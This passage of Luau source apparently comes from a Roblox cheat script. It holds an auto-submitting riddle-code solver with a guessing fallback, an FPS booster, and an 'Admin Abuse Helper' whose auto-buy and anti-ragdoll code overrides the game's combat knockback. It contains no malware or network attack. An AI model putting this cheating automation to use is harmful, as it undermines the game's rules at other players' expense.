        s.attempts[request.attemptKey] = nil
        s.retryAt = deps.now() + cooldownSeconds(message)
        emit("Retrying Riddle Submission After A Delay")
        schedule()
    end
    local guessPool, guessSeen = {}, {}
    for _, answer in pairs(RiddleDatabase) do
        local code = encoded(answer)
        if #code >= config.MinPartLength and #code <= config.MaxCodeLength and not guessSeen[code] then
            guessSeen[code] = true
            guessPool[#guessPool + 1] = code
        end
    end
    table.sort(guessPool)
    local function guess(maxLength)
        local choices = {}
        for _, code in ipairs(guessPool) do
            if #code <= maxLength then choices[#choices + 1] = code end
        end
        if #choices == 0 then return nil end
        return choices[(deps.random or math.random)(1, #choices)]
    end
    local function unresolved()
        for _, entry in ipairs(s.entries) do if not entry.value or entry.value == "" then return true end end
        return false
    end
    schedule = function()
        cancel(s.timer) s.timer = nil
        s.waitingForReady = false
        if not s.alive or not s.enabled or not s.armed or s.pending or #s.entries == 0 then return end
        for _, entry in ipairs(s.entries) do
            if entry.source == "Live" and (not entry.value or entry.value == "") then
                emit("Live Riddle Data Unavailable · Submission Paused")
                return
            end
        end
        if unresolved() and not s.settings.fallback then
            emit("Unknown Riddle Part · Submission Paused")
            return
        end
        local wait = unresolved() and s.settings.fallbackDelay or (config.RiddleAnswerDebounce or 0.12)
        -- Queued clues may already have waited while the game finished another
        -- request. Only wait for the remaining quiet period after the last clue.
        local elapsed = s.lastClueAt and math.max(0, deps.now() - s.lastClueAt) or 0
        local delay = math.max(0, wait - elapsed, (s.retryAt or 0) - deps.now())
        local function run()
            s.timer = nil
            if not s.alive or s.pending or not s.enabled or not s.armed then return end
            if unresolved() then
                if not s.settings.fallback then return end
                local remaining, unknown = config.MaxCodeLength, 0
                for _, entry in ipairs(s.entries) do
                    if not entry.value or entry.value == "" then unknown += 1
                    else remaining -= #entry.value end
                end
                local guesses = {}
                for i, entry in ipairs(s.entries) do
                    if not entry.value or entry.value == "" then
                        local answer = guess(remaining - (unknown - 1) * config.MinPartLength)
                        if not answer then emit("No Fallback Answer Fits The Code Limit") return end
                        guesses[i] = answer
                        remaining -= #answer
                        unknown -= 1
                    end
                end
                for i, entry in ipairs(s.entries) do
                    if guesses[i] then entry.value, entry.source = guesses[i], "Guess" end
                end
                refreshEntries()
            end
            submit()
        end
        if delay == 0 and deps.defer then s.timer = deps.defer(run)
        else s.timer = deps.after(delay, run) end
    end
    submit = function()
        if not s.alive or not s.enabled or not s.armed or s.pending or #s.entries == 0 then return end
        if s.retryAt and deps.now() < s.retryAt then schedule() return end
        s.retryAt = nil
        if unresolved() then return end
        local values, identities, guessed = {}, {}, false
        local announcement = s.entries[1].announcement
        local question = s.entries[1].announcementQuestion
        for _, entry in ipairs(s.entries) do
            values[#values + 1] = entry.value guessed = guessed or entry.source == "Guess"
            identities[#identities + 1] = tostring(entry.id)
            if entry.announcement ~= announcement then question = nil end
        end
        local code = table.concat(values)
        if #code < config.MinPartLength or #code > config.MaxCodeLength then
            emit("Answer Exceeds The Game's Code Limit") return
        end
        if s.redeemed[code] then
            emit("Riddle Code Already Redeemed · Waiting For Next Clue")
            return
        end
        if deps.skipReplayCode and deps.skipReplayCode(code) then
            s.waitingForReady = false
            emit("Already Checked · Waiting For A New Clue")
            return
        end
        local attemptKey = code .. ":" .. table.concat(identities, ",")
        if s.attempts[attemptKey] then emit("Waiting For The Next Riddle Clue...") return end
        local ready, reason = deps.ready()
        if not ready then
            s.waitingForReady = true
            emit(reason or "Waiting For The Code Box")
            s.timer = deps.after(config.RiddleRetryInterval or 0.05, function()
                s.timer, s.waitingForReady = nil, false
                submit()
            end)
            return
        end
        s.waitingForReady = false
        local request = {code = code, count = #s.entries, revision = s.revision, guessed = guessed,
            session = s.session, question = question, attemptKey = attemptKey, entryIds = {}}
        for _, entry in ipairs(s.entries) do request.entryIds[entry.id] = true end
        s.pending, s.lastSubmitted = request, code
        s.attempts[attemptKey] = true
        for _, entry in ipairs(s.entries) do entry.submitted = true end
        emit(guessed and "Submitting Fallback Guess..." or "Submitting Riddle Answer...")
        s.responseTimer = deps.after(config.ResponseTimeout or 18, function()
            if s.pending ~= request then return end
            emit("Game Response Delayed · Request Still Pending")
            -- Keep the flight identity. A late callback can finish it; no retry.
        end)
        local ok = pcall(deps.submit, code, function(success, message)
            if s.pending ~= request then return end
            cancel(s.responseTimer) s.responseTimer = nil s.pending = nil
            s.lastResponse = clean(message)
            local lower, result = s.lastResponse:lower(), "unclear"
            if success then result = "success"
            elseif lower:find("please wait", 1, true) or lower:find("cooldown", 1, true)
                or lower:find("too fast", 1, true) or lower:find("try again later", 1, true) then result = "rate"
            elseif lower:find("sold out", 1, true) or lower:find("expired", 1, true) then result = "unavailable"
            elseif lower:find("already", 1, true) and (lower:find("redeem", 1, true) or lower:find("used", 1, true)) then result = "used"
            elseif lower:find("invalid", 1, true) or lower:find("incorrect", 1, true) then result = "invalid"
            elseif lower == "confirm button could not be activated" or lower == "textbox rejected the code" then result = "adapter" end
            if result == "success" or result == "used" then s.redeemed[request.code] = deps.now() end
            -- A cooldown belongs to the game even if the old riddle was cleared.
            if result == "rate" then s.retryAt = deps.now() + cooldownSeconds(s.lastResponse) end
            if request.session ~= s.session then
                -- A reset/new riddle may have replaced every old entry. Consume
                -- only the request's IDs, never a prefix of the replacement queue.
                removeSubmitted(request)
                emit(s.enabled and (#s.entries > 0 and "New Riddle Part Collected" or "Waiting For Riddle Questions...")
                    or "AI Riddle Solver Off")
                if #s.entries > 0 then schedule() end
                return
            end
            if result == "rate" or result == "adapter" then retryTransient(request, s.lastResponse) return end
            local corrected = releaseSubmitted(request)
            if result == "unclear" then
                emit(s.lastResponse ~= "" and "Riddle Not Confirmed · " .. s.lastResponse
                    or "Riddle Not Confirmed · Answer Kept")
                return
            end
            if #s.entries == request.count then s.completedQuestion = request.question end
            if result == "invalid" then
                -- Keep a rejected prefix for later clues, and allow a fact learned
                -- during its flight to correct it without replaying the old code.
                emit(#s.entries > request.count and "New Riddle Part Collected" or "Game Rejected Riddle Code · Waiting For Next Clue")
                if corrected or #s.entries > request.count then schedule() end
            else
                removeSubmitted(request)
                local status = result == "success" and "Riddle Code Redeemed"
                    or result == "unavailable" and "Riddle Code Sold Out Or Expired"
                    or "Riddle Code Already Redeemed"
                emit(status)
                if deps.finished then deps.finished(result, s.lastResponse) end
                if #s.entries > 0 then schedule() end
            end
        end)
        if not ok and s.pending == request then
            cancel(s.responseTimer) s.responseTimer = nil s.pending = nil
            retryTransient(request, "Submit Adapter Failed")
        end
    end
    local function trusted(message, location, sender, remove)
        return s.alive and not remove and location == "Top" and type(message) == "string"
            and tonumber(sender) == config.SammyUserId
    end
    local function identity(message, sender, id)
        return id ~= nil and tostring(id) ~= "" and (tostring(sender) .. ":" .. tostring(id) .. ":" .. normalize(message)) or nil
    end
    local function duplicate(message, sender, id)
        local now, idKey = deps.now(), identity(message, sender, id)
        if idKey then
            local at = s.seenIds[idKey]
            return at ~= nil and now - at <= (config.MessageIdTTL or 600)
        end
        local at = s.seenText[normalize(message)]
        return at ~= nil and now - at < (config.RiddleDuplicateWindow or 0.35)
    end
    local function remember(message, sender, id)
        local now, identity = deps.now(), id ~= nil and tostring(id) or ""
        local idKey = identity ~= "" and (tostring(sender) .. ":" .. identity .. ":" .. normalize(message)) or nil
        local textKey = normalize(message)
        if duplicate(message, sender, id) then s.duplicateCount += 1 return false end
        if idKey then s.seenIds[idKey] = now else s.seenText[textKey] = now end
        local count = 0
        for cacheKey, at in pairs(s.seenIds) do
            count += 1
            if now - at > (config.MessageIdTTL or 600) then s.seenIds[cacheKey] = nil end
        end
        if count > (config.CacheLimit or 256) then
            local oldestKey, oldest
            for cacheKey, at in pairs(s.seenIds) do
                if not oldest or at < oldest then oldestKey, oldest = cacheKey, at end
            end
            if oldestKey then s.seenIds[oldestKey] = nil end
        end
        for cacheKey, at in pairs(s.seenText) do if now - at > 2 then s.seenText[cacheKey] = nil end end
        return true
    end
    function s:observe(message, duration, sound, location, sender, id, remove)
        if not trusted(message, location, sender, remove) then return false end
        local q = normalize(message):gsub("^the%s+riddle", "riddle")
        local body = q:match("^riddle%s+is%s*(.*)$") or q:match("^riddle%s+(.+)$")
        local control = q == "riddle" or q == "riddle is" or q == "making a riddle"
            or q == "im going to make a riddle" or q == "i am going to make a riddle"
            or q == "im gonna make a riddle" or q == "i will make a riddle"
            or q == "okay im going to make a riddle" or q == "okay im gonna make a riddle"
        if body then
            local setup = body:match("^%s*(.-)%s*$")
            if setup == "hard" or setup == "easy" or setup == "very hard" or setup == "soon"
                or setup == "ready" or setup == "later" or setup == "tonight" or setup == "tomorrow"
                or setup == "next" or setup == "next up" or setup == "starting" or setup == "coming"
                or setup:match("^coming%s+soon") or setup:match("^starting%s+soon")
                or setup:match("^going%s+to") or setup:match("^gonna%s+be") or setup:match("^about%s+to") then
                control = true
            end
        end
        if not control and not body then
            if q:find("%f[%w_]riddle%f[^%w_]") then control = true else return false end
        end
        if duplicate(message, sender, id) then return true, true, false end
        if control and not remember(message, sender, id) then return true, true, false end
        -- A fresh explicit marker starts a new riddle, including inline clues.
        -- Old native requests remain tracked while the new queue waits.
        if self.enabled then reset("Waiting For Riddle Questions...") end
        if self.enabled then self.armed = true end
        return true, control, true
    end
    function s:receive(message, duration, sound, location, sender, id, remove)
        if not self.enabled or not trusted(message, location, sender, remove) then return false end
        local q = normalize(message):gsub("^the%s+riddle", "riddle")
        local explicit = q:match("^riddle%s+is%s+") ~= nil or q:match("^riddle%s+") ~= nil
        if not self.armed and not explicit then return false end
        local entries = resolve(message)
        if #entries == 0 or key(message) == "" then return false end
        local questionKey = key(message)
        local questionText = normalize(payload(message))
        local resolved = false
        for _, entry in ipairs(entries) do
            if entry.value or entry.calendar or entry.source == "Live" then resolved = true break end
        end
        local looksLikeQuestion = explicit or resolved
            or clean(message):find("?", 1, true) ~= nil
            or questionText:match("^my%s") or questionText:match("^what%s") or questionText:match("^when%s")
            or questionText:match("^whats%s") or questionText:match("^who%s") or questionText:match("^how%s")
            or questionText:match("^where%s") or questionText:match("^why%s")
            or questionText:match("^which%s") or questionText:match("^name%s+of%s")
            or questionText:match("^color%s+of%s") or questionText:find("released", 1, true)
        if not looksLikeQuestion then return false end
        if not remember(message, sender, id) then return true end
        if not self.pending and #self.entries > 0 and self.lastClueAt
            and deps.now() - self.lastClueAt > (config.RiddleClueGap or 8) then
            reset("Waiting For Riddle Questions...")
        end
        -- A completed standalone question can be announced again with a fresh
        -- identity. Rejected answers must not turn that repeat into redred/33.
        if not self.pending and self.completedQuestion == questionKey then
            reset("Waiting For Riddle Questions...")
        end
        if #self.entries + #entries > (config.MaxParts or 12) then
            cancel(self.timer) self.timer = nil
            self.waitingForReady = false
            emit("Too Many Riddle Parts · Press Clear")
            return true
        end
        self.completedQuestion = nil
        self.lastClueAt = deps.now()
        nextAnnouncementId += 1
        for _, entry in ipairs(entries) do
            nextEntryId += 1
            entry.id, entry.announcement, entry.announcementQuestion = nextEntryId, nextAnnouncementId, questionKey
            self.entries[#self.entries + 1] = entry
            if not entry.value or entry.value == "" then self.unknownCount += 1 end
            self.lastMatched = entry.matched or entry.question
        end
        refreshEntries()
        emit(self.pending and "Riddle Part Queued During Submission" or "Riddle Answer " .. #self.entries .. " Collected")
        schedule()
        return true
    end
    function s:learn(message, duration, sound, location, sender, id, remove)
        if not self.settings.learnFacts or not trusted(message, location, sender, remove) then return false end
        local plain, q = clean(message), normalize(message)
        if plain:find("?", 1, true) or q:match("^riddle") or q:match("^the%s+riddle") or q:match("^question") or q:match("^code%s")
            or q:match("^what%s") or q:match("^whats%s") or q:match("^when%s") or q:match("^which%s")
            or q:match("^who%s") or q:match("^how%s") or q:match("^where%s") or q:match("^why%s") then return false end
        local subject, answer = plain:match("^%s*(.-)%s+[Ii][Ss]%s+(.+)%s*$")
        if not subject or not answer then return false end
        local subjectKey = key(subject)
        local allowed = subjectKey:match("^my%s+.+%s+name$") or subjectKey:match("^my%s+.+%s+color$")
            or subjectKey:match("^name%s+of%s+my%s+.+$") or subjectKey:match("^color%s+of%s+my%s+.+$")
            or RiddleDatabase[subjectKey] ~= nil or learnedValue(subjectKey) ~= nil
        if not allowed then return false end
        answer = answer:match("^%s*(.-)%s*$"):gsub("[%.!]$", "")
        local answerLower = answer:lower()
        if #answer == 0 or #answer > 50 or answer:find("[,;:+&]") or answerLower:find(" or ", 1, true)
            or answerLower:match("%s+and%s+.-%s+is%s+") or answerLower:match("%s+is%s+") then return false end
        if encoded(answer) == "" then return false end
        if not answer:match("^[%w%s%-']+$") then return false end
        local aliases = {subjectKey}
        local person = subjectKey:match("^my%s+(.+)%s+name$")
        if person then
            person = person:gsub("s$", "")
        else person = subjectKey:match("^name%s+of%s+my%s+(.+)$") end
        if person then
            aliases[#aliases + 1] = "name of my " .. person
            aliases[#aliases + 1] = "my " .. person .. "s name"
            aliases[#aliases + 1] = "my " .. person .. " name"
        end
        local colored = subjectKey:match("^my%s+(.+)%s+color$") or subjectKey:match("^color%s+of%s+my%s+(.+)$")
        if colored then
            aliases[#aliases + 1] = "color of my " .. colored
            aliases[#aliases + 1] = "my " .. colored .. " color"
            aliases[#aliases + 1] = "my color of my " .. colored
        end
        local record = {answer = answer, source = plain, learnedAt = deps.now()}
        for _, alias in ipairs(aliases) do
            if not self.learned[alias] then self.learnedCount += 1 end
            self.learned[alias] = record
        end
        local corrected = false
        for _, entry in ipairs(self.entries) do
            if not entry.calendar and entry.source ~= "Live" and not entry.submitted and self.learned[entry.question] == record then
                entry.value, entry.source = encoded(answer), "Learned"
                corrected = true
            end
        end
        refreshEntries()
        emit("Learned Sammy Fact: " .. subjectKey)
        if deps.factsChanged then deps.factsChanged(self.learned) end
        if corrected then schedule() end
        return true
    end
    function s:setEnabled(value, arm)
        self.enabled = value == true self.armed = self.enabled and arm ~= false
        reset(self.enabled and (self.armed and "Waiting For A Riddle..." or "Waiting For Sammy's Riddle Announcement")
            or "AI Riddle Solver Off")
    end
    function s:setArmed(value)
        self.armed = self.enabled and value == true
        if not self.armed then
            cancel(self.timer) self.timer = nil self.waitingForReady = false
        elseif #self.entries > 0 then schedule() end
    end
    function s:wake()
        if not self.waitingForReady or not self.enabled or self.pending then return end
        cancel(self.timer)
        self.timer, self.waitingForReady = nil, false
        submit()
    end
    function s:setSettings(settings)
        if settings.learnFacts ~= nil then self.settings.learnFacts = settings.learnFacts == true end
        if settings.fallback ~= nil then
            self.settings.fallback = settings.fallback == true
            if not self.settings.fallback then
                local cleared = false
                for _, entry in ipairs(self.entries) do
                    if entry.source == "Guess" and not entry.submitted then
                        entry.value, entry.source = nil, nil
                        cleared = true
                    end
                end
                if cleared then refreshEntries() end
            end
        end
        if settings.fallbackDelay ~= nil then self.settings.fallbackDelay = math.clamp(tonumber(settings.fallbackDelay) or 0.55, 0, 1) end
        emit() schedule()
        return true
    end
    function s:clear() reset() end
    function s:prepareRetype()
        if self.pending then return false end
        local attempted = self.attempts
        reset("Retyping Recent Announcements...")
        self.attempts = attempted
        return true
    end
    function s:stop()
        self.alive, self.enabled, self.waitingForReady = false, false, false
        cancel(self.timer) cancel(self.responseTimer) self.pending = nil
    end
    function s:snapshot()
        return {learnedFacts = self.learned, riddleSettings = self.settings, riddleRedeemed = self.redeemed,
            currentBrainrotFactRevision = self.currentBrainrotFactRevision, riddleFactRevision = self.riddleFactRevision,
            riddleRarityFactRevision = self.riddleRarityFactRevision,
            riddleBirthDateFactRevision = self.riddleBirthDateFactRevision,
            riddleLuckyBlockFactRevision = self.riddleLuckyBlockFactRevision,
            riddleColorFactRevision = self.riddleColorFactRevision,
            riddleArmed = self.armed, riddleLastMatched = self.lastMatched, riddleEnabled = self.enabled}
    end
    return s
end

-- FPS boost.
local function createFPSController(onChanged)
    local Lighting = game:GetService("Lighting")
    local MaterialService = game:GetService("MaterialService")
    local f = {enabled = false, busy = false, changedProperties = 0, textures = 0, stoppedTracks = 0}
    local records, touched, connections, watchedAnimators = {}, {}, {}, {}
    local watchedProperties, stoppedTracks = {}, {}
    local worker, generation = nil, 0
    local function notify() if onChanged then onChanged(f) end end
    local function change(object, property, value)
        local ok, old = pcall(function() return object[property] end)
        if not ok or old == value then return false end
        local keys = touched[object]
        if not keys then keys = {} touched[object] = keys end
        local success = pcall(function() object[property] = value end)
        if not success then return false end
        local record = keys[property]
        if not record then
            record = {object = object, property = property, old = old, applied = value}
            keys[property] = record
            records[#records + 1] = record
            f.changedProperties += 1
        else
            -- Keep the latest game-assigned appearance when an asset finishes loading.
            -- Our own writes do not reach this branch because old already equals value.
            record.old, record.applied = old, value
        end
        return true
    end
    local function enforceProperty(object, property, value, isTexture)
        local properties = watchedProperties[object]
        if not properties then properties = {} watchedProperties[object] = properties end
        if not properties[property] then
            local version, writing = generation, false
            local ok, connection = pcall(function()
                return object:GetPropertyChangedSignal(property):Connect(function()
                    if not f.enabled or generation ~= version or writing then return end
                    writing = true
                    if change(object, property, value) and isTexture then f.textures += 1 end
                    writing = false
                end)
            end)
            if ok then
                properties[property] = connection
                connections[#connections + 1] = connection
            end
        end
        if change(object, property, value) and isTexture then f.textures += 1 end
    end
    local function disconnectAll()
        for _, connection in ipairs(connections) do connection:Disconnect() end
        connections = {}
    end
    local function stopTrack(track, animator)
        if not f.enabled then return end
        local ok, snapshot = pcall(function()
            if not track.IsPlaying then return nil end
            return {track = track, animator = animator, position = track.TimePosition,
                speed = track.Speed, weight = track.WeightTarget}
        end)
        if ok and snapshot and pcall(track.Stop, track, 0) then
            stoppedTracks[track] = snapshot
            f.stoppedTracks += 1
        end
    end
    local function apply(object)
        if not f.enabled then return end
        if object:IsA("BasePart") and not object:IsA("Terrain") then
            -- Changing visual materials must not change the original physical properties.
            if object.Material ~= Enum.Material.SmoothPlastic then
                change(object, "CustomPhysicalProperties", object.CurrentPhysicalProperties)
                change(object, "Material", Enum.Material.SmoothPlastic)
            end
            enforceProperty(object, "MaterialVariant", "")
            change(object, "Reflectance", 0)
            change(object, "CastShadow", false)
            if object:IsA("MeshPart") then enforceProperty(object, "TextureID", "", true) end
            if object:IsA("UnionOperation") then change(object, "UsePartColor", true) end
        elseif object:IsA("SurfaceAppearance") then
            -- PBR maps override MeshPart.TextureID and most maps cannot be changed at runtime.
            if change(object, "Parent", nil) then f.textures += 1 end
        elseif object:IsA("Decal") or object:IsA("Texture") then
            if change(object, "Parent", nil) then f.textures += 1 end
        elseif object:IsA("FileMesh") then
            enforceProperty(object, "TextureId", "", true)
        elseif object:IsA("Shirt") then
            enforceProperty(object, "ShirtTemplate", "", true)
        elseif object:IsA("Pants") then
            enforceProperty(object, "PantsTemplate", "", true)
        elseif object:IsA("ShirtGraphic") then
            enforceProperty(object, "Graphic", "", true)
        elseif object:IsA("ParticleEmitter") or object:IsA("Trail") or object:IsA("Beam")
            or object:IsA("Smoke") or object:IsA("Fire") or object:IsA("Sparkles")
            or object:IsA("Light") or object:IsA("PostEffect") or object:IsA("Highlight") then
            enforceProperty(object, "Enabled", false)
            if object:IsA("ParticleEmitter") then pcall(object.Clear, object) end
        elseif object:IsA("Explosion") then
            enforceProperty(object, "Visible", false)
        elseif object:IsA("Sky") or object:IsA("Atmosphere") or object:IsA("Clouds") then
            change(object, "Parent", nil)
        elseif object:IsA("Animator") and not watchedAnimators[object] then
            watchedAnimators[object] = true
            local version = generation
            -- Listen before taking the snapshot so playback started during setup is caught.
            connections[#connections + 1] = object.AnimationPlayed:Connect(function(track)
                if generation == version then stopTrack(track, object) end
            end)
            local ok, tracks = pcall(object.GetPlayingAnimationTracks, object)
            if ok then
                for _, track in ipairs(tracks) do stopTrack(track, object) end
            end
        end
    end
    local selector = "BasePart, SurfaceAppearance, Decal, Texture, FileMesh, Shirt, Pants, ShirtGraphic, "
        .. "ParticleEmitter, Trail, Beam, Smoke, Fire, Sparkles, Light, PostEffect, Highlight, "
        .. "Explosion, Sky, Atmosphere, Clouds, Animator"
    function f:setEnabled(value)
        value = value == true
        if value == self.enabled then return end
        generation += 1
        local version = generation
        self.enabled, self.busy = value, false
        if worker then pcall(task.cancel, worker) worker = nil end
        disconnectAll()
        if not value then
            -- Restore detached appearance objects only if their original parent still exists.
            for i = #records, 1, -1 do
                local record = records[i]
                pcall(function()
                    if record.property == "Parent" and record.old and record.old.Parent == nil then return end
                    if record.object[record.property] == record.applied then
                        record.object[record.property] = record.old
                    end
                end)
            end
            for _, snapshot in pairs(stoppedTracks) do
                pcall(function()
                    if not snapshot.animator:IsDescendantOf(workspace) or snapshot.track.IsPlaying then return end
                    snapshot.track:Play(0, snapshot.weight, snapshot.speed)
                    snapshot.track.TimePosition = snapshot.position
                end)
            end
            records, touched, watchedAnimators, watchedProperties, stoppedTracks = {}, {}, {}, {}, {}
            if self.renderSettings and self.previousQuality then
                pcall(function()
                    if self.renderSettings.QualityLevel == Enum.QualityLevel.Level01 then
                        self.renderSettings.QualityLevel = self.previousQuality
                    end
                end)
            end
            self.renderSettings, self.previousQuality = nil, nil
            if self.materialOverride ~= nil then
                pcall(function()
                    if MaterialService:GetBaseMaterialOverride(Enum.Material.SmoothPlastic) == "" then
                        MaterialService:SetBaseMaterialOverride(Enum.Material.SmoothPlastic, self.materialOverride)
                    end
                end)
                self.materialOverride = nil
            end
            notify()
            return
        end
        self.changedProperties, self.textures, self.stoppedTracks = 0, 0, 0
        self.busy = true
        change(Lighting, "GlobalShadows", false)
        change(Lighting, "EnvironmentDiffuseScale", 0)
        change(Lighting, "EnvironmentSpecularScale", 0)
        change(workspace.Terrain, "WaterWaveSize", 0)
        change(workspace.Terrain, "WaterWaveSpeed", 0)
        change(workspace.Terrain, "WaterReflectance", 0)
        change(workspace.Terrain, "Decoration", false)
        local qualityOk, rendering = pcall(function() return settings().Rendering end)
        if qualityOk then
            local setOk = pcall(function()
                self.previousQuality = rendering.QualityLevel
                rendering.QualityLevel = Enum.QualityLevel.Level01
            end)
            if setOk then self.renderSettings = rendering end
        end
        local overrideOk, materialOverride = pcall(MaterialService.GetBaseMaterialOverride, MaterialService, Enum.Material.SmoothPlastic)
        if overrideOk then
            self.materialOverride = materialOverride
            pcall(MaterialService.SetBaseMaterialOverride, MaterialService, Enum.Material.SmoothPlastic, "")
        end
        connections[#connections + 1] = workspace.DescendantAdded:Connect(apply)
        connections[#connections + 1] = Lighting.DescendantAdded:Connect(apply)
        notify()
        worker = task.defer(function()
            local objects = workspace:QueryDescendants(selector)
            local lightingObjects = Lighting:QueryDescendants(selector)
            for _, object in ipairs(lightingObjects) do objects[#objects + 1] = object end
            for i, object in ipairs(objects) do
                if not self.enabled or generation ~= version then return end
                apply(object)
                if i % 180 == 0 then task.wait() end
            end
            if self.enabled and generation == version then
                self.busy, worker = false, nil
                notify()
            end
        end)
    end
    function f:stop() self:setEnabled(false) end
    return f
end

-- Admin Abuse Helper.
local function createAdminHelper(player, runService, saved, changed, deps)
    saved = saved or {}
    deps = deps or {}
    local promptService = game:GetService("ProximityPromptService")
    local h = {
        alive = true, autoBuy = saved.autoBuy == true, antiRagdoll = saved.antiRagdoll == true,
        lockPosition = saved.lockPosition == true, worker = nil, heartbeat = nil,
        characterConnection = nil, humanoidConnection = nil, lockedCFrame = nil,
        status = "Admin Abuse Helper Off",
    }
    local connections, characterConnections, antiConnections = {}, {}, {}
    local visiblePrompts, visibleCount = {}, 0
    local character, humanoid, root, antiRecord, lockRecord
    local activePrompt, elapsed = nil, 0
    local updateHeartbeat, attemptPurchase
    local controls, camera = deps.controls, deps.camera
    local function serverAuthority()
        if type(deps.serverAuthority) ~= "function" then return false end
        local ok, value = pcall(deps.serverAuthority)
        return ok and value == true
    end
    local function ragdollActive()
        local ok, value = pcall(function() return player:GetAttribute("RagdollEndTime") end)
        local clockOk, now = pcall(function() return workspace:GetServerTimeNow() end)
        return ok and clockOk and type(value) == "number" and value > now
    end
    local skeletalJoints = {Root = true, RootJoint = true, Waist = true, Neck = true,
        LeftShoulder = true, RightShoulder = true, LeftElbow = true, RightElbow = true,
        LeftWrist = true, RightWrist = true, LeftHip = true, RightHip = true,
        LeftKnee = true, RightKnee = true, LeftAnkle = true, RightAnkle = true}
    local protectedStates = {
        Enum.HumanoidStateType.Ragdoll, Enum.HumanoidStateType.FallingDown,
        Enum.HumanoidStateType.Physics, Enum.HumanoidStateType.PlatformStanding,
    }
    local function emit(message)
        if message then h.status = message end
        if changed then pcall(changed, h) end
    end
    local function disconnect(list)
        for _, connection in ipairs(list) do pcall(connection.Disconnect, connection) end
        table.clear(list)
    end
    local function connect(list, signal, callback)
        local connection = signal:Connect(callback)
        list[#list + 1] = connection
        return connection
    end
    local function cancelPurchase()
        local worker = h.worker
        h.worker, activePrompt = nil, nil
        if worker then pcall(task.cancel, worker) end
    end
    local function isBadState(state)
        for _, protected in ipairs(protectedStates) do
            if protected == state then return true end
        end
        return false
    end
    local function restoreAntiRagdoll()
        disconnect(antiConnections)
        h.humanoidConnection = nil
        local record = antiRecord
        antiRecord = nil
        if not record then return end
        for object, values in pairs(record.rig or {}) do
            pcall(function()
                if object.Enabled == values.applied then
                    local restored = values.applied
                    if ragdollActive() then restored = values.original end
                    object.Enabled = restored
                end
            end)
        end
        if controls and record.controlsChanged and not h.lockPosition then
            pcall(function() if controls.controlsEnabled == true and record.controlsEnabled == false and ragdollActive() then controls:Disable() end end)
        end
        if camera and record.cameraChanged and ragdollActive() then
            pcall(function() if camera.CameraSubject == record.humanoid then camera.CameraSubject = record.cameraSubject end end)
        end
        for state, enabled in pairs(record.states) do
            pcall(function()
                -- Restore only our applied false value; preserve game changes made
                -- while the toggle was active.
                if record.humanoid:GetStateEnabled(state) == false then
                    record.humanoid:SetStateEnabled(state, enabled)
                end
            end)
        end
        if record.platformChanged then
            pcall(function()
                if record.humanoid.PlatformStand == false then
                    record.humanoid.PlatformStand = record.platformStand and ragdollActive()
                end
            end)
        end
    end
    local function applyAntiRagdoll()
        restoreAntiRagdoll()
        if not h.alive or not h.antiRagdoll or not humanoid then return end
        local current = humanoid
        local clock = deps.now or os.clock
        local record = {humanoid = current, states = {}, platformStand = current.PlatformStand,
            platformChanged = false, rig = {}, controlsEnabled = controls and controls.controlsEnabled,
            cameraSubject = camera and camera.CameraSubject}
        antiRecord = record
        if not serverAuthority() then
            for _, state in ipairs(protectedStates) do
                local ok, enabled = pcall(current.GetStateEnabled, current, state)
                if ok then
                    record.states[state] = enabled
                    pcall(current.SetStateEnabled, current, state, false)
                end
            end
        end
        local writing, lastRecovery = false, -math.huge
        local impactUntil, ragdollUntil = 0, 0
        local safeVelocity, safeTime, safeRoot = Vector3.zero, clock(), nil
        local upwardSpeed, upwardTime, airborne = 0, clock(), false
        local jumpGeneration, safeJumpGeneration, jumpQueued = 0, 0, false
        local recover
        local function hitRoot()
            if not character or player.Character ~= character or current ~= humanoid or current.Health <= 0
                or not character:IsDescendantOf(workspace) then return nil end
            local part = root and root.Parent == character and root or character:FindFirstChild("HumanoidRootPart")
            if not part or not part:IsA("BasePart") or not part:IsDescendantOf(character) then return nil end
            return part
        end
        local function locallyControlled(part)
            return not serverAuthority() and not part.Anchored and not part:GetAttribute("NetworkOwnerSet")
        end
        local function jumpSpeed()
            if current.UseJumpPower then return math.max(0, current.JumpPower) end
            return math.sqrt(2 * math.max(0, workspace.Gravity) * math.max(0, current.JumpHeight))
        end
        local function startJump(fromState)
            if h.lockPosition or current.Health <= 0 then return end
            local now = clock()
            if fromState and jumpQueued and now - upwardTime <= 0.25 then
                jumpQueued = false
                return -- The state transition belongs to the already recorded input.
            end
            if not fromState and (current.FloorMaterial == Enum.Material.Air
                or current:GetState() == Enum.HumanoidStateType.Jumping) then return end
            upwardSpeed, upwardTime, airborne = jumpSpeed(), clock(), true
            jumpGeneration += 1
            jumpQueued = not fromState
        end
        local function markImpact()
            if writing or not h.alive or not h.antiRagdoll or current ~= humanoid or current.Health <= 0 then return end
            local now = clock()
            if now >= impactUntil and now >= ragdollUntil then
                -- Use the last clean sample, not velocity already contaminated by a hit.
                local part = hitRoot()
                local clean = part and part == safeRoot and now - safeTime <= 0.25
                local pendingJump = jumpQueued and now - upwardTime <= 0.25
                if not pendingJump and (not clean or jumpGeneration <= safeJumpGeneration) then
                    upwardSpeed = clean and math.max(0, safeVelocity.Y - math.max(0, workspace.Gravity) * (now - safeTime)) or 0
                    upwardTime = now
                    airborne = current.FloorMaterial == Enum.Material.Air
                    if current.Jump then startJump()
                    elseif not clean and current:GetState() == Enum.HumanoidStateType.Jumping then startJump(true) end
                end
            end
            -- CombatController can delay its impulse for up to one second.
            impactUntil = math.max(impactUntil, now + 1.1)
        end
        local function refreshRagdollWindow()
            local ok, endTime = pcall(function() return player:GetAttribute("RagdollEndTime") end)
            local clockOk, serverNow = pcall(function() return workspace:GetServerTimeNow() end)
            if ok and clockOk and type(endTime) == "number" and endTime > serverNow then
                markImpact()
                ragdollUntil = clock() + endTime - serverNow
            else ragdollUntil = 0 end
        end
        local function correctMotion(sample)
            if not h.alive or not h.antiRagdoll then return end
            local part = hitRoot()
            if not part then return end
            local now = clock()
            if now >= impactUntil and now >= ragdollUntil then
                if sample ~= false then
                    safeVelocity, safeTime, safeRoot = part.AssemblyLinearVelocity, now, part
                    safeJumpGeneration = jumpGeneration
                end
                return
            end
            if not locallyControlled(part) then return end
            if recover then recover() end
            local velocity = part.AssemblyLinearVelocity
            local walkSpeed = math.max(0, current.WalkSpeed)
            local planarSpeed = math.sqrt(velocity.X * velocity.X + velocity.Z * velocity.Z)
            local cleanSpeed = safeRoot == part and math.sqrt(safeVelocity.X * safeVelocity.X + safeVelocity.Z * safeVelocity.Z) or 0
            local planarLimit = math.max(walkSpeed, math.min(cleanSpeed, walkSpeed * 1.5))
            -- Allow normal walking/sprinting. Large hit impulses follow the player's input.
